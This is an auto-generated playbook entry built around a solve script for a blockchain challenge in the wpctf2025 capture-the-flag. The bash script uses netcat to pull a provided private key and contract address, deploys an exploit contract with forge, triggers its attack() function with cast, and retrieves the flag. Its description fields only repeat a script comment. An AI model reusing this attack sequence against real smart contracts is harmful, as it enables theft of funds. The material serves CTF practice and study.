# attack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4FC463A507CF8E32`
> Repository: WuerthPhoenix/wpctf2025
> Original path: challenges/misc/medium/blockchain/exploit/attack.sh
> Source: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/misc/medium/blockchain/exploit/attack.sh
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Wpctf 2025
**Difficulty:** 

## Description

!/usr/bin/env bash Retrieve attacker private key and target contract address

## Concept

!/usr/bin/env bash Retrieve attacker private key and target contract address

## Objective

Use the documented attack script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- attack
- miscellaneous

## Tools

netcat

## Phases

### analysis: Review the documented script

!/usr/bin/env bash Retrieve attacker private key and target contract address

**Expected:** The script's inputs and assumptions match the target.

### exploitation: attack

Run the documented attack script with challenge-specific values.

```bash
#!/usr/bin/env bash

set -euo pipefail

if [ "$#" -ne 3 ]; then
    echo "Usage: $0   "
    exit 1
fi

IP="$1"
PORT_NETCAT="$2"
PORT_RPC="$3"

timeout 10 nc "$IP" "$PORT_NETCAT" >/dev/null || true

# Retrieve attacker private key and target contract address
ATTACKER_PRIV_KEY=$(echo "" | nc "$IP" "$PORT_NETCAT" | grep 'Private key' | awk -F 'Private key     :  ' '{print $2}')
echo "Attacker Private Key: $ATTACKER_PRIV_KEY"
TARGET_CONTRACT_ADDR=$(echo "" | nc "$IP" "$PORT_NETCAT" | grep 'Target contract' | awk -F 'Target contract :  ' '{print $2}')
echo "Target Contract Address: $TARGET_CONTRACT_ADDR"

ATTACKER_CONTRACT_ADDRESS="$(forge create exploit/Attacker.sol:Exploit --rpc-url "$IP":"$PORT_RPC" --private-key "$ATTACKER_PRIV_KEY" --broadcast --constructor-args "$TARGET_CONTRACT_ADDR" | grep -oE 'Deployed to: 0x[a-fA-F0-9]{40}' | awk '{print $3}')"
echo "Attacker Contract Address: $ATTACKER_CONTRACT_ADDRESS"

cast send --rpc-url "$IP":"$PORT_RPC" --private-key "$ATTACKER_PRIV_KEY" "$ATTACKER_CONTRACT_ADDRESS" "attack()" --gas-limit 700000000
echo "Attack transaction sent."

FLAG=$(echo "3" | nc "$IP" "$PORT_NETCAT" | grep 'Flag' | awk -F 'Flag: ' '{print $2}')
echo "Flag: $FLAG"
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `WuerthPhoenix/wpctf2025`
- Path: `challenges/misc/medium/blockchain/exploit/attack.sh`
- Commit: `8dfbc16c6dcc43976fcd225208d5e466def5781a`
- URL: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/misc/medium/blockchain/exploit/attack.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
